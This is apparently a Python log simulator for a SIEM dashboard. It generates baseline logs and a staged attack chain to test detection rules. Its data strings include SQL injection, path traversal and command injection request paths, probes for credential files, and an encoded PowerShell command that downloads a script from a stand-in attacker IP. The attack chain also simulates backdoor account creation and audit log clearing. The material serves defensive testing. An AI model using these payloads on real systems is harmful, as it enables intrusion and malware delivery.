"""Realistic log simulator: 24h baseline, a multi-stage attack chain, and a live stream.

Run directly to write sample logs and seed the database:
    python simulator.py            # seed (only if the DB is empty)
    python simulator.py --force    # seed again
    python simulator.py --stream   # keep sending live events until Ctrl+C
"""
import argparse
import base64
import json
import os
import random
import sys
import threading
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path
from urllib.parse import quote

import db
from ingest import ingest_lines, run_detection_safely

BASE_DIR = Path(__file__).resolve().parent.parent
SAMPLE_DIR = Path(os.environ.get("SIEM_SAMPLE_DIR", BASE_DIR / "sample_logs"))
MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]

ATTACKER = "203.0.113.66"       # external, documentation range, used as the attacker per spec
SPRAYER = "198.51.100.23"       # second external source for password spraying
INTERNAL_HOSTS = ["10.0.0.12", "10.0.0.25", "192.168.1.40", "192.168.1.77"]
USERS = ["j.smith", "a.khan", "m.lopez", "r.patel", "svc_backup", "k.nguyen"]
WIN_HOSTS = ["WS-FIN-07", "WS-HR-02", "DC01"]
LINUX_HOST = "web01"
PATHS = ["/", "/index.html", "/login", "/api/status", "/static/app.js", "/static/style.css",
         "/products?id=12", "/cart", "/api/orders", "/images/logo.png"]
SCAN_PATHS = ["/wp-admin/", "/phpmyadmin/", "/.env", "/.git/config", "/backup.zip",
              "/xmlrpc.php", "/server-status", "/admin/", "/config.bak", "/.aws/credentials"]
EXPLOIT_PATHS = ["/search?q=' OR 1=1--", "/products?id=1 UNION SELECT username,password FROM users",
                 "/files?name=../../../../etc/passwd", "/ping?host=127.0.0.1;cat /etc/passwd",
                 "/cgi-bin/test.cgi?cmd=id"]
PS_PAYLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.66/a.ps1')"
ENC_PS = ("powershell.exe -nop -w hidden -enc "
          + base64.b64encode(PS_PAYLOAD.encode("utf-16-le")).decode("ascii"))


def fmt_web(dt):
    return f"{dt:%d}/{MON[dt.month - 1]}/{dt:%Y}:{dt:%H:%M:%S} +0000"


def fmt_syslog(dt):
    return f"{MON[dt.month - 1]} {dt.day:>2} {dt:%H:%M:%S}"


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


BROWSER_UA = "Mozilla/5.0 (X11; Linux x86_64)"
SCANNER_UA = "gobuster/3.6"
SQLMAP_UA = "sqlmap/1.8.3#stable (https://sqlmap.org)"


def web_line(dt, ip, path, status, size, method="GET", ua=BROWSER_UA):
    # Real access logs never contain raw spaces, so the path is percent-encoded.
    path = quote(path, safe="/?=&%'();,:+*")
    return (f'{ip} - - [{fmt_web(dt)}] "{method} {path} HTTP/1.1" {status} {size} '
            f'"-" "{ua}"')


def auth_line(dt, proc, msg, pid=None):
    tag = f"{proc}[{pid}]" if pid else proc
    return f"{fmt_syslog(dt)} {LINUX_HOST} {tag}: {msg}"


def win_line(dt, code, host, user=None, ip=None, message=None, **extra):
    rec = {"EventID": code, "TimeCreated": iso(dt), "Computer": host}
    if user:
        rec["TargetUserName"] = user
    if ip:
        rec["IpAddress"] = ip
    if message:
        rec["Message"] = message
    rec.update(extra)
    return json.dumps(rec, separators=(",", ":"))


def baseline(now, rng):
    """Return (web, linux_auth, windows) lists of raw lines covering the last 24 hours."""
    start = now - timedelta(hours=24)
    web, auth, win = [], [], []
    for _ in range(260):
        dt = start + timedelta(seconds=rng.randint(0, 24 * 3600))
        ip = rng.choice(INTERNAL_HOSTS + [f"198.51.100.{rng.randint(2, 200)}"])
        path = rng.choice(PATHS)
        roll = rng.random()
        if roll < 0.04:
            web.append(web_line(dt, ip, rng.choice(SCAN_PATHS[:3]), 404, 153))
        elif roll < 0.06:
            web.append(web_line(dt, ip, rng.choice(PATHS), 500, 301))
        elif roll < 0.08:
            web.append(web_line(dt, ip, "/login", 401, 188, "POST"))
        else:
            web.append(web_line(dt, ip, path, 200, rng.randint(400, 9000)))
    for _ in range(140):
        dt = start + timedelta(seconds=rng.randint(0, 24 * 3600))
        user = rng.choice(USERS)
        ip = rng.choice(INTERNAL_HOSTS)
        if rng.random() < 0.7:
            auth.append(auth_line(dt, "sshd", f"Accepted publickey for {user} from {ip} port "
                                  f"{rng.randint(40000, 60000)} ssh2", rng.randint(1000, 9999)))
        elif rng.random() < 0.6:
            auth.append(auth_line(dt, "sudo", f" {user} : TTY=pts/0 ; PWD=/home/{user} ; "
                                  f"USER=root ; COMMAND=/usr/bin/apt update"))
        else:
            auth.append(auth_line(dt, "sshd", f"Failed password for {user} from {ip} port "
                                  f"{rng.randint(40000, 60000)} ssh2", rng.randint(1000, 9999)))
    for _ in range(70):
        dt = start + timedelta(seconds=rng.randint(0, 24 * 3600))
        host = rng.choice(WIN_HOSTS)
        user = rng.choice(USERS)
        if rng.random() < 0.6:
            win.append(win_line(dt, 4624, host, user=user, ip=rng.choice(INTERNAL_HOSTS),
                                Message="An account was successfully logged on."))
        else:
            win.append(win_line(dt, 4688, host, user=user,
                                ProcessName=r"C:\Windows\System32\svchost.exe",
                                CommandLine="svchost.exe -k netsvcs -p"))
    return web, auth, win


def attack_anchor(now):
    """Start the attack at 01:40 local time on the latest night that is inside the last 24h.

    Login rules check the hour of day, so the chain sits in the small hours (01:40 to about 03:00).
    """
    local_now = now.astimezone()
    anchor = local_now.replace(hour=1, minute=40, second=0, microsecond=0)
    if anchor > local_now:
        anchor -= timedelta(days=1)
    return anchor.astimezone(timezone.utc)


def attack_chain(now, rng):
    """Multi-stage attack from ATTACKER on web01 and WS-FIN-07, plus spraying from SPRAYER."""
    t0 = attack_anchor(now)
    web, auth, win = [], [], []
    # Stage 1: web reconnaissance and exploit attempts (LH-010, LH-011)
    for i, p in enumerate(SCAN_PATHS * 2):
        web.append(web_line(t0 + timedelta(seconds=i * 6), ATTACKER, p, 404, 153, ua=SCANNER_UA))
    for i, p in enumerate(EXPLOIT_PATHS):
        web.append(web_line(t0 + timedelta(minutes=2, seconds=i * 20), ATTACKER, p, 500, 210,
                            ua=SQLMAP_UA))
    # Stage 2: SSH brute force on web01, then success (LH-001, LH-003)
    b0 = t0 + timedelta(minutes=10)
    for i in range(14):
        auth.append(auth_line(b0 + timedelta(seconds=i * 8), "sshd",
                              f"Failed password for j.smith from {ATTACKER} port {50000 + i} ssh2",
                              4411))
    auth.append(auth_line(b0 + timedelta(minutes=2), "sshd",
                          f"Accepted password for j.smith from {ATTACKER} port 50020 ssh2", 4412))
    # Stage 3: post-login actions on web01 (LH-005, LH-006 on Linux)
    c0 = b0 + timedelta(minutes=4)
    auth.append(auth_line(c0, "sudo", " j.smith : TTY=pts/0 ; PWD=/home/j.smith ; USER=root ; "
                          "COMMAND=/usr/sbin/useradd -m backup_svc"))
    auth.append(auth_line(c0 + timedelta(seconds=2), "useradd",
                          "new user: name=backup_svc, UID=1002, GID=1002, home=/home/backup_svc, "
                          "shell=/bin/bash", 4450))
    auth.append(auth_line(c0 + timedelta(seconds=30), "usermod",
                          "add 'backup_svc' to group 'sudo'", 4455))
    # Stage 4: brute force on WS-FIN-07 then success, account creation, privileged group (LH-001/003/005/006)
    w0 = t0 + timedelta(minutes=20)
    for i in range(12):
        win.append(win_line(w0 + timedelta(seconds=i * 20), 4625, "WS-FIN-07", user="j.smith",
                            ip=ATTACKER, Message="An account failed to log on."))
    win.append(win_line(w0 + timedelta(minutes=5), 4624, "WS-FIN-07", user="j.smith",
                        ip=ATTACKER, Message="An account was successfully logged on."))
    win.append(win_line(w0 + timedelta(minutes=6), 4720, "WS-FIN-07", user="svc_helpdesk",
                        SubjectUserName="j.smith", Message="A user account was created."))
    win.append(win_line(w0 + timedelta(minutes=7), 4732, "WS-FIN-07", user="Administrators",
                        MemberName="svc_helpdesk", GroupName="Administrators",
                        SubjectUserName="j.smith",
                        Message="A member was added to a security-enabled local group."))
    # Stage 5: persistence and execution (LH-007, LH-009)
    win.append(win_line(w0 + timedelta(minutes=9), 7045, "WS-FIN-07",
                        ServiceName="UpdaterSvc", ImagePath=r"C:\Users\Public\updater.exe -s",
                        SubjectUserName="svc_helpdesk",
                        Message="A service was installed in the system."))
    win.append(win_line(w0 + timedelta(minutes=10), 4688, "WS-FIN-07", user="svc_helpdesk",
                        ProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        CommandLine=ENC_PS))
    # Stage 6: anti-forensics (LH-008)
    win.append(win_line(w0 + timedelta(minutes=14), 1102, "WS-FIN-07", user="svc_helpdesk",
                        Message="The audit log was cleared."))
    # Password spraying from SPRAYER across several accounts (LH-002)
    s0 = t0 + timedelta(hours=1, minutes=5)
    for i, user in enumerate(USERS + ["admin", "administrator"]):
        auth.append(auth_line(s0 + timedelta(seconds=i * 15), "sshd",
                              f"Failed password for {user} from {SPRAYER} port {52000 + i} ssh2",
                              4480))
    return web, auth, win


def write_samples(web, auth, win):
    SAMPLE_DIR.mkdir(parents=True, exist_ok=True)
    (SAMPLE_DIR / "web_access.log").write_text("\n".join(web) + "\n", encoding="utf-8")
    (SAMPLE_DIR / "linux_auth.log").write_text("\n".join(auth) + "\n", encoding="utf-8")
    (SAMPLE_DIR / "windows_events.jsonl").write_text("\n".join(win) + "\n", encoding="utf-8")


def _web_sort_key(line):
    # Apache/Nginx timestamp: [13/Dec/2026:10:00:00 +0000]
    start = line.find("[") + 1
    try:
        return datetime.strptime(line[start:start + 20], "%d/%b/%Y:%H:%M:%S")
    except ValueError:
        return datetime.min


def _syslog_sort_key(line):
    # Syslog timestamp: "Dec 13 10:00:00" (year is not in the line; order within one year is enough)
    try:
        return datetime.strptime(line[:15], "%b %d %H:%M:%S")
    except ValueError:
        return datetime.min


def seed(force=False):
    if not force and db.count_events() > 0:
        return {"seeded": False, "reason": "database already has events"}
    now = datetime.now(timezone.utc).replace(microsecond=0)
    rng = random.Random(20261214)
    b_web, b_auth, b_win = baseline(now, rng)
    a_web, a_auth, a_win = attack_chain(now, rng)
    web = sorted(b_web + a_web, key=_web_sort_key)
    auth = sorted(b_auth + a_auth, key=_syslog_sort_key)
    win = sorted(b_win + a_win, key=lambda l: json.loads(l)["TimeCreated"])
    write_samples(web, auth, win)
    if force:
        with db._lock:
            conn = db.connect()
            try:
                for table in ("events", "alerts"):
                    conn.execute(f"DELETE FROM {table}")
                conn.commit()
            finally:
                conn.close()
    results = {
        "web": ingest_lines("web", web, default_host="web01", run_detect=False),
        "linux_auth": ingest_lines("linux_auth", auth, default_host="web01", run_detect=False),
        "windows": ingest_lines("windows", win, run_detect=False),
    }
    detection = run_detection_safely()
    db.set_meta("seeded_at", iso(now))
    return {"seeded": True, "results": results, "detection": detection}


class LiveStreamer:
    """Sends a small batch of new events every couple of seconds, until stopped."""

    def __init__(self, interval=2.0, seed_value=None):
        self.interval = interval
        self.rng = random.Random(seed_value)
        self._stop = threading.Event()
        self._thread = None
        self.sent = 0

    def running(self):
        return bool(self._thread and self._thread.is_alive())

    def start(self):
        if self.running():
            return False
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True, name="siem-live")
        self._thread.start()
        return True

    def stop(self):
        self._stop.set()
        if self._thread and self._thread.is_alive() and threading.current_thread() is not self._thread:
            self._thread.join(timeout=5)

    def _batch(self, now):
        web, auth, win = [], [], []
        for _ in range(self.rng.randint(2, 5)):
            roll = self.rng.random()
            if roll < 0.5:
                web.append(web_line(now, self.rng.choice(INTERNAL_HOSTS), self.rng.choice(PATHS),
                                    200, self.rng.randint(300, 5000)))
            elif roll < 0.7:
                ip = ATTACKER if self.rng.random() < 0.5 else self.rng.choice(INTERNAL_HOSTS)
                auth.append(auth_line(now, "sshd", f"Failed password for {self.rng.choice(USERS)} "
                                      f"from {ip} port 55000 ssh2", 9001))
            else:
                win.append(win_line(now, 4624, self.rng.choice(WIN_HOSTS),
                                    user=self.rng.choice(USERS),
                                    ip=self.rng.choice(INTERNAL_HOSTS),
                                    Message="An account was successfully logged on."))
        return web, auth, win

    def _run(self):
        while not self._stop.is_set():
            now = datetime.now(timezone.utc).replace(microsecond=0)
            web, auth, win = self._batch(now)
            for source, lines in (("web", web), ("linux_auth", auth), ("windows", win)):
                if lines:
                    res = ingest_lines(source, lines, default_host="web01", run_detect=False)
                    self.sent += res["accepted"]
            run_detection_safely()
            self._stop.wait(self.interval)


def main():
    parser = argparse.ArgumentParser(description="SIEM log simulator")
    parser.add_argument("--force", action="store_true", help="reseed even if events exist")
    parser.add_argument("--stream", "--live", dest="stream", action="store_true",
                        help="stream live events until Ctrl+C (same as --live)")
    args = parser.parse_args()
    db.init_db()
    result = seed(force=args.force)
    print(json.dumps(result, indent=2))
    if args.stream:
        streamer = LiveStreamer()
        streamer.start()
        print("Streaming live events. Press Ctrl+C to stop.")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            streamer.stop()
    return 0


if __name__ == "__main__":
    sys.exit(main())
